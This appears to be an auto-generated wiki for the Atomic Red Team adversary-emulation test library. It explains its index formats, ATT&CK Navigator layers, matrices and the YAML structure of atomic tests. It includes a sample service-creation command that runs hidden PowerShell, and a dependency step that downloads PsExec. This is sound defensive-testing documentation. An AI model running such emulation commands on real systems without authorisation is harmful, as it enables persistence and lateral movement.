    
    MasterIndex --> CSVGenerator["CSV Generator"]
    WindowsIndex --> CSVGenerator
    LinuxIndex --> CSVGenerator
    MacOSIndex --> CSVGenerator
    CloudIndex --> CSVGenerator
    
    CSVGenerator --> MasterCSV["Master CSV<br>(index.csv)"]
    CSVGenerator --> WindowsCSV["Windows CSV<br>(windows-index.csv)"]
    CSVGenerator --> LinuxCSV["Linux CSV<br>(linux-index.csv)"]
    CSVGenerator --> MacOSCSV["macOS CSV<br>(macos-index.csv)"]
    CSVGenerator --> CloudCSV["Cloud CSV<br>(iaas-index.csv)"]
    
    MasterIndex --> MDGenerator["Markdown Generator"]
    WindowsIndex --> MDGenerator
    LinuxIndex --> MDGenerator
    MacOSIndex --> MDGenerator
    CloudIndex --> MDGenerator
    
    MDGenerator --> MasterMD["Master Markdown<br>(index.md)"]
    MDGenerator --> WindowsMD["Windows Markdown<br>(windows-index.md)"]
    MDGenerator --> LinuxMD["Linux Markdown<br>(linux-index.md)"]
    MDGenerator --> MacOSMD["macOS Markdown<br>(macos-index.md)"]
    MDGenerator --> CloudMD["Cloud Markdown<br>(iaas-index.md)"]
    
    MasterIndex --> NavGenerator["Navigator Layer Generator"]
    WindowsIndex --> NavGenerator
    LinuxIndex --> NavGenerator
    MacOSIndex --> NavGenerator
    CloudIndex --> NavGenerator
    
    NavGenerator --> MasterNav["Master Navigator Layer<br>(art-navigator-layer.json)"]
    NavGenerator --> WindowsNav["Windows Navigator Layer<br>(art-navigator-layer-windows.json)"]
    NavGenerator --> LinuxNav["Linux Navigator Layer<br>(art-navigator-layer-linux.json)"]
    NavGenerator --> MacOSNav["macOS Navigator Layer<br>(art-navigator-layer-macos.json)"]
    NavGenerator --> CloudNav["Cloud Navigator Layer<br>(art-navigator-layer-iaas.json)"]
    
    MasterIndex --> MatrixGenerator["Matrix Generator"]
    WindowsIndex --> MatrixGenerator
    LinuxIndex --> MatrixGenerator
    MacOSIndex --> MatrixGenerator
    CloudIndex --> MatrixGenerator
    
    MatrixGenerator --> MasterMatrix["Master Matrix<br>(matrix.md)"]
    MatrixGenerator --> WindowsMatrix["Windows Matrix<br>(windows-matrix.md)"]
    MatrixGenerator --> LinuxMatrix["Linux Matrix<br>(linux-matrix.md)"]
    MatrixGenerator --> MacOSMatrix["macOS Matrix<br>(macos-matrix.md)"]
    MatrixGenerator --> CloudMatrix["Cloud Matrix<br>(iaas-matrix.md)"]
```

Sources: [atomics/Indexes/index.yaml](), [atomics/Indexes/Indexes-CSV/index.csv](), [atomics/Indexes/Indexes-Markdown/index.md](), [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](), [atomics/Indexes/Matrices/matrix.md]()

## Uses of Index Files

The index files serve multiple important purposes within the Atomic Red Team ecosystem:

1. **Test Discovery**: Users can browse tests by ATT&CK tactic/technique to find relevant tests for their security validation needs
2. **Coverage Analysis**: Security teams can analyze which ATT&CK techniques have test coverage and identify gaps
3. **Test Selection**: Tests can be filtered by platform, tactic, or technique for targeted security validation
4. **Documentation**: Provides structured documentation of the test library for users
5. **Integration**: Enables integration with other tools through machine-readable formats
6. **Visualization**: Supports visualization of test coverage in the ATT&CK matrix

The different index formats serve different use cases:
- **YAML**: Primary source of truth, automation, tooling
- **CSV**: Spreadsheet analysis, simple filtering
- **Markdown**: Human-readable documentation
- **Navigator Layers**: Visual coverage analysis
- **Matrix Files**: Visual browsing by tactic

Sources: [README.md:8-16]()

---

# Page: ATT&CK Navigator Layers

# ATT&CK Navigator Layers

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json](atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json)
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json)
- [atomics/Indexes/Indexes-CSV/index.csv](atomics/Indexes/Indexes-CSV/index.csv)
- [atomics/Indexes/Indexes-CSV/windows-index.csv](atomics/Indexes/Indexes-CSV/windows-index.csv)
- [atomics/Indexes/Indexes-Markdown/index.md](atomics/Indexes/Indexes-Markdown/index.md)
- [atomics/Indexes/Indexes-Markdown/windows-index.md](atomics/Indexes/Indexes-Markdown/windows-index.md)
- [atomics/Indexes/Matrices/matrix.md](atomics/Indexes/Matrices/matrix.md)
- [atomics/Indexes/Matrices/windows-matrix.md](atomics/Indexes/Matrices/windows-matrix.md)
- [atomics/Indexes/index.yaml](atomics/Indexes/index.yaml)
- [atomics/Indexes/windows-index.yaml](atomics/Indexes/windows-index.yaml)
- [atomics/T1112/T1112.md](atomics/T1112/T1112.md)
- [atomics/used_guids.txt](atomics/used_guids.txt)

</details>



This page explains how ATT&CK Navigator layers are generated within the Atomic Red Team framework and how they are used to visualize test coverage across the MITRE ATT&CK matrix. The Navigator layers provide a heat map visualization that shows which ATT&CK techniques have atomic tests implemented and the relative density of test coverage.

For information about the broader Atomic Test Indexing System, see [Atomic Test Indexing System](#2), and for details on other index formats, see [Index Files and Formats](#2.1).

## Overview of ATT&CK Navigator Layers

MITRE ATT&CK Navigator layers are JSON files that define how to visualize coverage, scores, or other metadata across the ATT&CK framework's techniques and tactics. In the context of Atomic Red Team, these layers show which ATT&CK techniques have atomic tests implemented and how many tests exist for each technique.

The Atomic Red Team repository generates several Navigator layer files:
- Master layer covering all platforms (`art-navigator-layer.json`)
- Platform-specific layers (e.g., `art-navigator-layer-windows.json`)

These files can be loaded into the [MITRE ATT&CK Navigator](https://mitre-attack.github.io/attack-navigator/) web application to visualize test coverage.

Sources: [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](), [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json]()

## Generation Process

### Navigator Layer Generation in the Indexing System

Navigator layers are derived from the master index file, which aggregates information from all atomic test YAML files in the repository.

```mermaid
flowchart TD
    subgraph "Atomic Test Sources"
        YAML["Atomic Test YAML Files"]
    end
    
    subgraph "Indexing System"
        MasterIndex["Master Index\nindex.yaml"]
        WindowsIndex["Windows Index\nwindows-index.yaml"]
        LinuxIndex["Linux Index\nlinux-index.yaml"]
        MacOSIndex["macOS Index\nmacos-index.yaml"]
        CloudIndex["Cloud Index\niaas-index.yaml"]
    end
    
    subgraph "Navigator Layers"
        MasterNav["Master Navigator Layer\nart-navigator-layer.json"]
        WindowsNav["Windows Navigator Layer\nart-navigator-layer-windows.json"]
        LinuxNav["Linux Navigator Layer\nart-navigator-layer-linux.json"]
        MacOSNav["macOS Navigator Layer\nart-navigator-layer-macos.json"]
        CloudNav["Cloud Navigator Layer\nart-navigator-layer-iaas.json"]
    end
    
    YAML --> MasterIndex
    MasterIndex --> WindowsIndex
    MasterIndex --> LinuxIndex
    MasterIndex --> MacOSIndex
    MasterIndex --> CloudIndex
    
    MasterIndex --> MasterNav
    WindowsIndex --> WindowsNav
    LinuxIndex --> LinuxNav
    MacOSIndex --> MacOSNav
    CloudIndex --> CloudNav
```

Sources: [atomics/Indexes/index.yaml](), [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](), [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json]()

## Structure of Navigator Layer Files

Navigator layer files are JSON documents with a specific schema required by the ATT&CK Navigator application. The key components include:

```mermaid
classDiagram
    class "NavigatorLayer" {
        name: String
        versions: Object
        description: String
        domain: String
        filters: Object
        gradient: Object
        legendItems: Array
        techniques: Array
    }
    
    class "Technique" {
        techniqueID: String
        score: Number
        enabled: Boolean
        links: Array
        comment: String (optional)
    }
    
    class "Link" {
        label: String
        url: String
    }
    
    class "Gradient" {
        colors: Array
        minValue: Number
        maxValue: Number
    }
    
    class "LegendItem" {
        label: String
        color: String
    }
    
    NavigatorLayer "1" -- "*" Technique: contains
    Technique "1" -- "*" Link: has
    NavigatorLayer "1" -- "1" Gradient: defines
    NavigatorLayer "1" -- "*" LegendItem: defines
```

Sources: [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json:1-30]()

### Key Fields in Navigator Layer Files

| Field | Description |
|-------|-------------|
| `name` | Layer name displayed in the Navigator |
| `versions` | Compatibility information for ATT&CK framework and Navigator versions |
| `description` | Text description of the layer purpose |
| `domain` | ATT&CK domain (enterprise-attack, mobile-attack, ics-attack) |
| `gradient` | Color settings for technique visualization |
| `legendItems` | Labels that explain the meaning of colors |
| `techniques` | Array of technique objects with scores and metadata |

Each technique object contains:
- `techniqueID`: The ATT&CK technique ID (e.g., "T1055.011")
- `score`: A numeric value (typically reflecting the number of tests)
- `enabled`: Boolean indicating if the technique should be displayed
- `links`: Array of link objects to relevant resources (like atomic test definitions)
- `comment`: Optional string with details about available tests

Sources: [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json:1-100]()

## Score Calculation and Representation

The `score` value in each technique object typically represents the number of atomic tests available for that technique. The Navigator uses these scores to apply color intensity based on the gradient settings:

```mermaid
flowchart TD
    subgraph "Score Calculation Process"
        CountTests["Count Atomic Tests\nper Technique"]
        AssignScore["Assign Score to\nTechnique in Layer"]
        GenerateGradient["Generate Color\nGradient Scale"]
    end
    
    CountTests --> AssignScore
    AssignScore --> GenerateGradient
    
    subgraph "Visual Representation"
        LowCoverage["Low Coverage\n(1-2 tests)\nLight Color"]
        MediumCoverage["Medium Coverage\n(3-9 tests)\nMedium Color"]
        HighCoverage["High Coverage\n(10+ tests)\nDark Color"]
    end
    
    GenerateGradient --> LowCoverage
    GenerateGradient --> MediumCoverage
    GenerateGradient --> HighCoverage
```

Sources: [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json:4-12]()

## Platform-Specific Layers

The Atomic Red Team repository generates separate Navigator layers for different platforms:

1. **Master Layer** (`art-navigator-layer.json`): Includes all techniques with atomic tests across all platforms
2. **Windows Layer** (`art-navigator-layer-windows.json`): Only includes techniques with Windows-compatible tests
3. **Linux Layer** (`art-navigator-layer-linux.json`): Only includes techniques with Linux-compatible tests  
4. **macOS Layer** (`art-navigator-layer-macos.json`): Only includes techniques with macOS-compatible tests
5. **Cloud Layer** (`art-navigator-layer-iaas.json`): Only includes techniques with cloud-compatible tests

Each platform-specific layer follows the same structure but filters techniques based on platform compatibility.

Sources: [atomics/Indexes/windows-index.yaml](), [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json:1-5]()

## Using Navigator Layers

To use the Navigator layers:

1. Download the desired layer file from the repository
2. Visit the [MITRE ATT&CK Navigator](https://mitre-attack.github.io/attack-navigator/) website
3. Click "Open Existing Layer" and upload the JSON file
4. The Navigator will display a heat map visualization of Atomic Red Team test coverage

The resulting visualization shows:
- Colored cells for techniques with atomic tests
- Darker colors for techniques with more tests
- White or uncolored cells for techniques without tests

This visualization helps users understand which areas of the ATT&CK framework have test coverage and identify gaps where new tests might be needed.

### Relationship to Matrix Documentation

Navigator layers provide a visual representation of test coverage, while matrix documentation files provide a text-based listing of the same information:

```mermaid
flowchart LR
    MasterIndex["Master Index\nindex.yaml"] --> NavigatorLayers["Navigator Layers\n(Visual Coverage)"]
    MasterIndex --> MatrixFiles["Matrix Files\n(Text Coverage)"]
    
    subgraph "Visual Coverage"
        MasterNav["Master Navigator Layer\nart-navigator-layer.json"]
        PlatformNav["Platform Navigator Layers\n(Windows, Linux, etc.)"]
    end
    
    subgraph "Text Coverage"
        MasterMatrix["Master Matrix\nmatrix.md"]
        PlatformMatrix["Platform Matrices\n(Windows, Linux, etc.)"]
    end
    
    NavigatorLayers --> MasterNav
    NavigatorLayers --> PlatformNav
    MatrixFiles --> MasterMatrix
    MatrixFiles --> PlatformMatrix
```

For more information about matrix documentation, see [ATT&CK Matrices](#2.3).

Sources: [atomics/Indexes/Matrices/matrix.md](), [atomics/Indexes/Matrices/windows-matrix.md]()

## Technical Implementation

The Navigator layers are automatically generated as part of the Atomic Red Team build and documentation process. The process:

1. Scans all atomic test YAML files to build the master index
2. Filters the index by platform to create platform-specific indexes
3. Processes each index to generate the corresponding Navigator layer
4. For each technique, counts the number of atomic tests and sets that as the score
5. Adds links to the corresponding technique documentation

The resulting JSON files are stored in the `atomics/Indexes/Attack-Navigator-Layers/` directory.

Sources: [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](), [atomics/Indexes/index.yaml]()

## Practical Applications

ATT&CK Navigator layers serve several practical purposes in the Atomic Red Team ecosystem:

1. **Coverage Analysis**: Quickly identify which ATT&CK techniques have test coverage and which don't
2. **Test Planning**: Identify gaps in coverage to prioritize future test development
3. **Test Selection**: Visually select techniques to test based on their availability
4. **Progress Tracking**: Compare layer files over time to visualize test coverage improvements
5. **Reporting**: Generate visual representations of security test coverage for management reporting

These visualizations help organizations plan and execute their security testing strategies more effectively by providing an intuitive view of available tests across the ATT&CK framework.

Sources: [README.md]()

---

# Page: ATT&CK Matrices

# ATT&CK Matrices

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json](atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json)
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json)
- [atomics/Indexes/Indexes-CSV/index.csv](atomics/Indexes/Indexes-CSV/index.csv)
- [atomics/Indexes/Indexes-CSV/windows-index.csv](atomics/Indexes/Indexes-CSV/windows-index.csv)
- [atomics/Indexes/Indexes-Markdown/index.md](atomics/Indexes/Indexes-Markdown/index.md)
- [atomics/Indexes/Indexes-Markdown/windows-index.md](atomics/Indexes/Indexes-Markdown/windows-index.md)
- [atomics/Indexes/Matrices/matrix.md](atomics/Indexes/Matrices/matrix.md)
- [atomics/Indexes/Matrices/windows-matrix.md](atomics/Indexes/Matrices/windows-matrix.md)
- [atomics/Indexes/index.yaml](atomics/Indexes/index.yaml)
- [atomics/Indexes/windows-index.yaml](atomics/Indexes/windows-index.yaml)
- [atomics/T1112/T1112.md](atomics/T1112/T1112.md)
- [atomics/used_guids.txt](atomics/used_guids.txt)

</details>



## Purpose and Scope

ATT&CK Matrices in Atomic Red Team provide a visual representation of available atomic tests organized according to the MITRE ATT&CK framework's tactics and techniques. These matrices serve as navigational tools to help security practitioners quickly identify available tests for specific tactics and techniques, understand coverage gaps, and plan comprehensive security testing activities. For information about ATT&CK Navigator Layers, which provide an alternative visualization for test coverage, see [ATT&CK Navigator Layers](#2.2).

Sources: [atomics/Indexes/Matrices/matrix.md](), [atomics/Indexes/Matrices/windows-matrix.md]()

## Matrix Types and Structure

Atomic Red Team generates several types of matrices to accommodate different testing scenarios:

1. **Master Matrix** - Contains all atomic tests across all supported platforms
2. **Platform-specific Matrices** - Separate matrices for Windows, Linux, macOS, and cloud environments
3. **Custom Matrices** - Can be generated for specific subsets of techniques or platforms

Each matrix is structured as a table with:
- **Columns**: Representing the 12 ATT&CK tactics (initial-access, execution, persistence, etc.)
- **Rows**: Containing available techniques organized by tactic
- **Cells**: Containing links to atomic test implementations or "CONTRIBUTE A TEST" placeholders for gaps

```mermaid
graph TD
    subgraph "Matrix Structure"
        Tactic1["Tactic (Column)"] --- Tech1["Technique Cell"]
        Tactic1 --- Tech2["Technique Cell"]
        Tactic2["Tactic (Column)"] --- Tech3["Technique Cell"]
        Tactic2 --- Tech4["Technique Cell"]
    end

    subgraph "Technique Cell Content"
        Tech1 --> Link["Link to Technique Doc"] 
        Tech1 --> Tests["Available Test Count"]
        Tech1 --> Contribute["CONTRIBUTE A TEST link (if no tests)"]
    end
```

Sources: [atomics/Indexes/Matrices/matrix.md](), [atomics/Indexes/Matrices/windows-matrix.md]()

## Matrix Generation Process

ATT&CK Matrices are generated as part of the Atomic Red Team indexing system. The generation process flows from the master YAML index to platform-specific indexes, which are then transformed into various formats including the matrix documents.

```mermaid
graph TD
    MasterIndex["Master Index (index.yaml)"] --> WindowsIndex["Windows Index"]
    MasterIndex --> LinuxIndex["Linux Index"]
    MasterIndex --> MacOSIndex["macOS Index"]
    MasterIndex --> CloudIndex["Cloud Index"]
    
    MasterIndex --> MasterMatrix["matrix.md"]
    WindowsIndex --> WindowsMatrix["windows-matrix.md"]
    LinuxIndex --> LinuxMatrix["linux-matrix.md"]
    MacOSIndex --> MacOSMatrix["macos-matrix.md"]
    
    subgraph "Matrix File Contents"
        MatrixComponents["1. Markdown Table Header\n2. Tactic Column Headers\n3. Technique Rows & Links\n4. Contribution Placeholders"]
    end
    
    MasterMatrix --> MatrixComponents
    WindowsMatrix --> MatrixComponents
```

Sources: [atomics/Indexes/Indexes-CSV/index.csv](), [atomics/Indexes/Matrices/matrix.md]()

## Sample Matrix Content

Below is a simplified example of how techniques appear in the matrices. Each cell typically contains a link to the technique documentation and either links to available tests or a contribution placeholder.

| initial-access | execution | defense-evasion | ... |
|----------------|-----------|-----------------|-----|
| [Phishing: Spearphishing Link](../../T1566.002/T1566.002.md) | [Scheduled Task/Job](../../T1053.005/T1053.005.md) | [Process Injection: EWM](../../T1055.011/T1055.011.md) | ... |
| [Replication Through Removable Media](../../T1091/T1091.md) | [Windows Management Instrumentation](../../T1047/T1047.md) | [Signed Binary Proxy Execution: Rundll32](../../T1218.011/T1218.011.md) | ... |
| Compromise Supply Chain [CONTRIBUTE A TEST] | [User Execution: Malicious File](../../T1204.002/T1204.002.md) | Fileless Storage [CONTRIBUTE A TEST] | ... |

Sources: [atomics/Indexes/Matrices/matrix.md:4-10]()

## Relationship to Other Index Formats

ATT&CK Matrices are one of several index formats generated by the Atomic Red Team indexing system. They complement other formats to provide different views and use cases for atomic tests.

```mermaid
graph TD
    IndexSystem["Atomic Test Indexing System"]
    
    IndexSystem --> YAMLIndex["YAML Index Files\n(Master & Platform-specific)"]
    
    YAMLIndex --> CSVIndexes["CSV Indexes\nindex.csv, windows-index.csv, etc."]
    YAMLIndex --> MDIndexes["Markdown Indexes\nindex.md, windows-index.md, etc."]
    YAMLIndex --> NavLayers["ATT&CK Navigator Layers\nart-navigator-layer.json, etc."]
    YAMLIndex --> Matrices["ATT&CK Matrices\nmatrix.md, windows-matrix.md, etc."]
    
    subgraph "Index Format Purposes"
        CSVIndexes --> CSVPurpose["Tabular data for\nspreadsheet analysis"]
        MDIndexes --> MDPurpose["Human-readable browsing\nby tactic & technique"]
        NavLayers --> NavPurpose["Visual heatmap using\nATT&CK Navigator"]
        Matrices --> MatrixPurpose["Grid view of test coverage\nacross tactics & techniques"]
    end
```

Sources: [atomics/Indexes/Indexes-CSV/index.csv](), [atomics/Indexes/Indexes-Markdown/index.md](), [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json]()

## Matrix Data Sources

The matrices are generated from detailed technique information in the master index. Each technique entry contains metadata extracted from MITRE ATT&CK, along with Atomic Red Team-specific test information.

```mermaid
graph TD
    YAMLEntry["YAML Technique Entry"] --> TechMetadata["Technique Metadata\n- ID (e.g., T1055.011)\n- Name\n- Description\n- Platforms"]
    
    YAMLEntry --> AtomicTests["Atomic Tests\n- Name\n- GUID\n- Supported Platforms\n- Executor Type"]
    
    TechMetadata --> MatrixEntry["Matrix Entry\n- Tactic Column Placement\n- Technique Display Name\n- Link to Documentation"]
    
    AtomicTests --> TestAvailability["Test Availability in Matrix\n- Link to Tests\n- or CONTRIBUTE placeholder"]
```

Sources: [atomics/Indexes/index.yaml:3-101]()

## Working with ATT&CK Matrices

### Use Cases

1. **Gap Analysis**: Identify techniques without implemented tests (marked with "CONTRIBUTE A TEST")
2. **Test Selection**: Find available tests for specific tactics or techniques
3. **Test Planning**: Plan comprehensive security validation across the entire ATT&CK framework
4. **Documentation Navigation**: Use matrices as an entry point to explore available atomic tests

### Platform-Specific Testing

For environment-specific testing, use the appropriate platform matrix:
- `windows-matrix.md` - Tests applicable to Windows environments
- `linux-matrix.md` - Tests applicable to Linux environments
- `macos-matrix.md` - Tests applicable to macOS environments
- `matrix.md` - Complete matrix with all tests across platforms

Sources: [atomics/Indexes/Matrices/windows-matrix.md](), [atomics/Indexes/Matrices/matrix.md]()

## Example Matrix Entry Detail

Each cell in the matrix typically contains:

1. **Technique Link**: Hyperlink to the technique documentation page
2. **Test Status**: Indicated by either:
   - Direct link to tests (if implemented)
   - "CONTRIBUTE A TEST" placeholder with contribution guide link (if no tests exist)

For example, the "Process Injection: Extra Window Memory Injection" technique (T1055.011) entry links to its documentation and contains one atomic test for Windows.

Sources: [atomics/Indexes/Matrices/matrix.md:4](), [atomics/Indexes/index.yaml:3-101]()

## Matrix Generation Infrastructure

The matrix generation process is part of the larger Atomic Red Team documentation generation system. The process begins with atomic test YAML files, which are processed into various index formats including the matrices.

```mermaid
graph TD
    AtomicYAMLs["Atomic Test YAML Files"] --> MasterIndex["Master Index (index.yaml)"]
    MasterIndex --> PlatformIndexes["Platform-specific Indexes"]
    
    PlatformIndexes --> MatrixGeneration["Matrix Generation Process"]
    MatrixGeneration --> Matrices["Matrix Markdown Files\n- matrix.md\n- windows-matrix.md\n- linux-matrix.md\n- macos-matrix.md"]
    
    subgraph "Matrix File Structure"
        MDHeader["Markdown Table Header"] --> TacticColumns["Tactic Columns Definition"]
        TacticColumns --> TechniqueRows["Technique Rows with Links"]
    end
    
    Matrices --> MDHeader
```

Sources: [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](), [atomics/Indexes/windows-index.yaml]()

## Conclusion

ATT&CK Matrices provide a comprehensive overview of Atomic Red Team's test coverage organized by the MITRE ATT&CK framework's tactics and techniques. They serve as both a navigational tool and a gap analysis mechanism, helping security teams plan and execute thorough security validation exercises. The matrices are automatically generated as part of the Atomic Red Team indexing system, ensuring they stay current with the latest atomic tests.

Sources: [README.md](), [atomics/Indexes/Matrices/matrix.md](), [atomics/Indexes/Matrices/windows-matrix.md]()

---

# Page: Atomic Test Structure

# Atomic Test Structure

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/workflows/validate-terraform.yml](.github/workflows/validate-terraform.yml)
- [atomic_red_team/atomic_doc_template.md.erb](atomic_red_team/atomic_doc_template.md.erb)
- [atomics/T1003.001/T1003.001.yaml](atomics/T1003.001/T1003.001.yaml)
- [atomics/T1003.002/T1003.002.md](atomics/T1003.002/T1003.002.md)
- [atomics/T1003.002/T1003.002.yaml](atomics/T1003.002/T1003.002.yaml)
- [atomics/T1003/T1003.md](atomics/T1003/T1003.md)
- [atomics/T1003/T1003.yaml](atomics/T1003/T1003.yaml)
- [atomics/T1027/T1027.md](atomics/T1027/T1027.md)
- [atomics/T1027/T1027.yaml](atomics/T1027/T1027.yaml)
- [atomics/T1030/T1030.yaml](atomics/T1030/T1030.yaml)
- [atomics/T1046/T1046.md](atomics/T1046/T1046.md)
- [atomics/T1046/T1046.yaml](atomics/T1046/T1046.yaml)
- [atomics/T1049/T1049.yaml](atomics/T1049/T1049.yaml)
- [atomics/T1078.003/T1078.003.md](atomics/T1078.003/T1078.003.md)
- [atomics/T1078.003/T1078.003.yaml](atomics/T1078.003/T1078.003.yaml)
- [atomics/T1083/T1083.md](atomics/T1083/T1083.md)
- [atomics/T1090.001/T1090.001.yaml](atomics/T1090.001/T1090.001.yaml)
- [atomics/T1110.003/T1110.003.yaml](atomics/T1110.003/T1110.003.yaml)
- [atomics/T1120/T1120.yaml](atomics/T1120/T1120.yaml)
- [atomics/T1135/T1135.md](atomics/T1135/T1135.md)
- [atomics/T1135/T1135.yaml](atomics/T1135/T1135.yaml)
- [atomics/T1187/T1187.yaml](atomics/T1187/T1187.yaml)
- [atomics/T1485/T1485.md](atomics/T1485/T1485.md)
- [atomics/T1518.001/T1518.001.md](atomics/T1518.001/T1518.001.md)
- [atomics/T1518.001/T1518.001.yaml](atomics/T1518.001/T1518.001.yaml)
- [atomics/T1518/T1518.md](atomics/T1518/T1518.md)
- [atomics/T1518/T1518.yaml](atomics/T1518/T1518.yaml)
- [atomics/T1547.006/T1547.006.yaml](atomics/T1547.006/T1547.006.yaml)
- [atomics/T1547.006/src/macos_kextload.c](atomics/T1547.006/src/macos_kextload.c)
- [atomics/T1548.002/T1548.002.yaml](atomics/T1548.002/T1548.002.yaml)
- [atomics/T1552.006/T1552.006.yaml](atomics/T1552.006/T1552.006.yaml)
- [atomics/T1553.004/T1553.004.md](atomics/T1553.004/T1553.004.md)
- [atomics/T1553.004/T1553.004.yaml](atomics/T1553.004/T1553.004.yaml)
- [atomics/T1555.003/T1555.003.md](atomics/T1555.003/T1555.003.md)
- [atomics/T1555.003/T1555.003.yaml](atomics/T1555.003/T1555.003.yaml)
- [atomics/T1555/T1555.yaml](atomics/T1555/T1555.yaml)
- [atomics/T1558.003/T1558.003.yaml](atomics/T1558.003/T1558.003.yaml)
- [atomics/T1562.001/T1562.001.yaml](atomics/T1562.001/T1562.001.yaml)
- [atomics/T1569.002/T1569.002.yaml](atomics/T1569.002/T1569.002.yaml)

</details>



This document provides a detailed explanation of how atomic tests are structured within the Atomic Red Team framework. It covers the components of an atomic test definition, their relationships, and how they function together to create executable security tests that simulate adversary techniques.

For information about how atomic tests are indexed and organized, see [Atomic Test Indexing System](#2). For details about executing tests, see [Test Execution Flow](#3.1).

## Core Components of an Atomic Test

An atomic test is defined in YAML format and follows a standardized structure that enables consistent execution across different platforms. Every atomic test belongs to a specific MITRE ATT&CK technique and is designed to validate detection and prevention capabilities for that technique.

### Atomic Test Definition Diagram

```mermaid
flowchart TD
    subgraph "Atomic Test"
        ID["attack_technique"]
        DisplayName["display_name"]
        AtomicTests["atomic_tests"]
        
        subgraph "Test Definition"
            Name["name"]
            GUID["auto_generated_guid"]
            Description["description"]
            Platforms["supported_platforms"]
            InputArgs["input_arguments"]
            Dependencies["dependencies"]
            Executor["executor"]
        end
        
        subgraph "Input Arguments"
            ArgName["argument_name"]
            ArgDescription["description"]
            ArgType["type"]
            ArgDefault["default"]
        end
        
        subgraph "Dependencies"
            DepDescription["description"]
            PrereqCommand["prereq_command"]
            GetPrereqCommand["get_prereq_command"]
        end
        
        subgraph "Executor"
            ExecType["name"]
            Command["command"]
            CleanupCommand["cleanup_command"]
            Elevation["elevation_required"]
        end
    end
    
    ID --> DisplayName
    DisplayName --> AtomicTests
    AtomicTests --> Test Definition
    InputArgs --- ArgName
    ArgName --- ArgDescription
    ArgName --- ArgType
    ArgName --- ArgDefault
    Dependencies --- DepDescription
    Dependencies --- PrereqCommand
    Dependencies --- GetPrereqCommand
    Executor --- ExecType
    Executor --- Command
    Executor --- CleanupCommand
    Executor --- Elevation
```

Sources: [atomics/T1562.001/T1562.001.yaml:1-41](), [atomics/T1003/T1003.yaml:1-45]()

### Required Fields

The following table lists the required and optional fields in an atomic test definition:

| Field | Required | Description |
|-------|----------|-------------|
| attack_technique | Yes | The MITRE ATT&CK technique ID |
| display_name | Yes | Human-readable name of the technique |
| atomic_tests | Yes | Array of individual test definitions |
| name | Yes | Name of the specific test |
| auto_generated_guid | Yes | Unique identifier for the test |
| description | Yes | Detailed explanation of what the test does |
| supported_platforms | Yes | List of platforms where the test can run |
| input_arguments | No | Parameters that can be customized |
| dependencies | No | Prerequisites needed before execution |
| executor | Yes | Defines how to execute the test |
| executor.name | Yes | The type of executor (cmd, powershell, sh, etc.) |
| executor.command | Yes | The command to execute |
| executor.cleanup_command | No | Command to restore the system after execution |
| executor.elevation_required | No | Whether admin/root privileges are needed |

Sources: [atomics/T1562.001/T1562.001.yaml:1-41](), [atomics/T1003/T1003.yaml:1-45](), [atomic_red_team/atomic_doc_template.md.erb:1-40]()

## Input Arguments

Input arguments allow tests to be parameterized, making them flexible and reusable. Each argument has a name, description, type, and default value.

### Input Argument Types

| Type | Description | Example |
|------|-------------|---------|
| string | Text values | `"localhost"` |
| path | File system paths | `"C:\Windows\System32\cmd.exe"` |
| url | Web addresses | `"https://example.com/file.exe"` |
| integer | Numeric values | `1234` |

### Example Input Arguments

```yaml
input_arguments:
  computer_name:
    description: Computer name to find a mount on.
    type: string
    default: localhost
  service_name:
    description: Name of service to create
    type: string
    default: ARTService
  executable_command:
    description: Command to execute as a service
    type: string
    default: '%COMSPEC% /c powershell.exe -nop -w hidden -command New-Item -ItemType File C:\art-marker.txt'
```

Sources: [atomics/T1135/T1135.yaml:10-14](), [atomics/T1569.002/T1569.002.yaml:15-23]()

## Dependencies

Dependencies define prerequisites required for the test to run successfully. Each dependency includes a description, a command to check if the prerequisite is met, and a command to satisfy the prerequisite if needed.

### Dependencies Structure

```mermaid
flowchart TD
    Test["Atomic Test"] --> Dependencies["Dependencies"]
    Dependencies --> Check["prereq_command"]
    Dependencies --> Install["get_prereq_command"]
    
    Check -->|"Exit Code 0"| Satisfied["Prerequisite Satisfied"]
    Check -->|"Exit Code != 0"| Unsatisfied["Prerequisite Not Satisfied"]
    Unsatisfied --> Install
    Install --> Satisfied
    Satisfied --> Execute["Execute Test"]
```

Sources: [atomics/T1562.001/T1562.001.yaml:27-34](), [atomics/T1046/T1046.yaml:42-62]()

### Example Dependencies

```yaml
dependencies:
  - description: |
      PsExec tool from Sysinternals must exist in the ExternalPayloads directory
    prereq_command: |
      if (Test-Path "PathToAtomicsFolder\..\ExternalPayloads\PsExec.exe") { exit 0} else { exit 1}
    get_prereq_command: |
      New-Item -Type Directory "PathToAtomicsFolder\..\ExternalPayloads\" -ErrorAction Ignore -Force | Out-Null
      Invoke-WebRequest "https://download.sysinternals.com/files/PSTools.zip" -OutFile "PathToAtomicsFolder\..\ExternalPayloads\PsTools.zip"
      Expand-Archive "PathToAtomicsFolder\..\ExternalPayloads\PsTools.zip" "PathToAtomicsFolder\..\ExternalPayloads\PsTools" -Force
      Copy-Item "PathToAtomicsFolder\..\ExternalPayloads\PsTools\PsExec.exe" "PathToAtomicsFolder\..\ExternalPayloads\PsExec.exe" -Force
